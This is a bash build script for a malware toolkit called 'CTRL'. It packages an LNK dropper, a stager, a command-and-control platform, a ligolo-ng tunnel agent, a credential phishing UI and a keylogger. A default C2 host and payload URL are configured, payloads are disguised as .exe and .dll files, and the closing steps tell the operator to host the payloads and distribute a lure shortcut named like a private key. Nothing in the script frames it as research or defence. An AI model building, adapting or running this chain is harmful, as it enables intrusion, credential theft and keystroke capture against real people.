#!/bin/bash
##############################################################################
# CTRL Toolkit — Build All Components
##############################################################################
# Builds the complete CTRL attack chain:
#   - LNK dropper
#   - PowerShell stager
#   - CTRL management platform
#   - ligolo-ng agent
#   - Credential phishing UI
#   - Keylogger
#
# Usage:
#   ./build_all.sh [C2_HOST] [C2_PORT] [PAYLOAD_URL]
#
# Example:
#   ./build_all.sh hui228.ru 7000 http://hui228.ru:8080
##############################################################################

set -e  # Exit on error

# ──────────────────────────────────────────────────────────────────
# Configuration
# ──────────────────────────────────────────────────────────────────

C2_HOST="${1:-hui228.ru}"
C2_PORT="${2:-7000}"
PAYLOAD_URL="${3:-http://hui228.ru:8080}"

SCRIPT_DIR="$( cd "$( dirname "${BASH_SOURCE[0]}" )" && pwd )"
ROOT_DIR="$(dirname "$SCRIPT_DIR")"
PAYLOAD_DIR="$ROOT_DIR/payloads"
CTRL_TOOLKIT_DIR="$ROOT_DIR/ctrl_toolkit"

echo "╔═══════════════════════════════════════════════════════════╗"
echo "║  CTRL Toolkit — Build Script                             ║"
echo "╚═══════════════════════════════════════════════════════════╝"
echo ""
echo "Configuration:"
echo "  C2 Host:     $C2_HOST"
echo "  C2 Port:     $C2_PORT"
echo "  Payload URL: $PAYLOAD_URL"
echo "  Output:      $PAYLOAD_DIR"
echo ""

# ──────────────────────────────────────────────────────────────────
# Step 1: Prepare directories
# ──────────────────────────────────────────────────────────────────

echo "[1/6] Preparing directories..."
mkdir -p "$PAYLOAD_DIR"

# ──────────────────────────────────────────────────────────────────
# Step 2: Generate LNK dropper
# ──────────────────────────────────────────────────────────────────

echo "[2/6] Generating LNK dropper..."
cd "$ROOT_DIR"
python3 lnk_generator.py \
    --c2 "$C2_HOST" \
    --port "$C2_PORT" \
    --payload-url "$PAYLOAD_URL" \
    --output "$PAYLOAD_DIR"

# ──────────────────────────────────────────────────────────────────
# Step 3: Build CTRL management platform
# ──────────────────────────────────────────────────────────────────

echo "[3/6] Building CTRL management platform..."

# Copy Python scripts to payloads directory (they will be downloaded by stager)
cp "$CTRL_TOOLKIT_DIR/ctrl_management.py" "$PAYLOAD_DIR/ctrl.exe"
echo "  → ctrl.exe (Python script)"

# ──────────────────────────────────────────────────────────────────
# Step 4: Copy/Build ligolo-ng agent
# ──────────────────────────────────────────────────────────────────

echo "[4/6] Preparing ligolo-ng agent..."

# Check if ligolo-agent binary exists
LIGOLO_AGENT=""
if [ -f "$CTRL_TOOLKIT_DIR/ligolo-agent.exe" ]; then
    LIGOLO_AGENT="$CTRL_TOOLKIT_DIR/ligolo-agent.exe"
elif [ -f "$CTRL_TOOLKIT_DIR/ligolo-agent" ]; then
    LIGOLO_AGENT="$CTRL_TOOLKIT_DIR/ligolo-agent"
elif command -v ligolo-agent &> /dev/null; then
    LIGOLO_AGENT=$(command -v ligolo-agent)
fi

if [ -n "$LIGOLO_AGENT" ]; then
    cp "$LIGOLO_AGENT" "$PAYLOAD_DIR/ligolo_agent.exe"
    echo "  → ligolo_agent.exe (copied from $LIGOLO_AGENT)"
else
    echo "  ⚠ ligolo-agent binary not found"
    echo "    Download from: https://github.com/nicocha30/ligolo-ng/releases"
    echo "    Place as: $CTRL_TOOLKIT_DIR/ligolo-agent.exe"
    echo ""
    echo "    For now, using wrapper as placeholder..."
    cp "$CTRL_TOOLKIT_DIR/ligolo_wrapper.py" "$PAYLOAD_DIR/ligolo_agent.exe"
fi

# ──────────────────────────────────────────────────────────────────
# Step 5: Copy credential phishing UI
# ──────────────────────────────────────────────────────────────────

echo "[5/6] Preparing credential phishing UI..."
cp "$CTRL_TOOLKIT_DIR/credential_phish.py" "$PAYLOAD_DIR/credential_phish.exe"
echo "  → credential_phish.exe (Python script)"

# ──────────────────────────────────────────────────────────────────
# Step 6: Copy keylogger
# ──────────────────────────────────────────────────────────────────

echo "[6/6] Preparing keylogger..."
cp "$CTRL_TOOLKIT_DIR/keylogger.py" "$PAYLOAD_DIR/keylogger.dll"
echo "  → keylogger.dll (Python script)"

# Additional: RDP enabler (placeholder)
echo "  → rdp_enabler.exe (placeholder - not implemented)"
echo "#!/bin/bash" > "$PAYLOAD_DIR/rdp_enabler.exe"
echo "# RDP enabler placeholder" >> "$PAYLOAD_DIR/rdp_enabler.exe"
chmod +x "$PAYLOAD_DIR/rdp_enabler.exe"

# ──────────────────────────────────────────────────────────────────
# Summary
# ──────────────────────────────────────────────────────────────────

echo ""
echo "╔═══════════════════════════════════════════════════════════╗"
echo "║  Build Complete!                                          ║"
echo "╚═══════════════════════════════════════════════════════════╝"
echo ""
echo "Generated payloads in: $PAYLOAD_DIR"
echo ""
ls -lh "$PAYLOAD_DIR"
echo ""
echo "Next steps:"
echo ""
echo "  1. Start ligolo-ng server:"
echo "     cd $ROOT_DIR/c2_server"
echo "    ./ligolo_server_setup.sh $C2_HOST"
echo ""
echo "  2. Host payloads:"
echo "     cd $PAYLOAD_DIR"
echo "     python3 -m http.server 8080"
echo ""
echo "  3. Distribute LNK dropper:"
echo "     $PAYLOAD_DIR/Private Key #kfxm7p9q_yek.lnk"
echo ""
echo "  4. Monitor connections:"
echo "     tail -f /tmp/ligolo-server.log"
echo ""
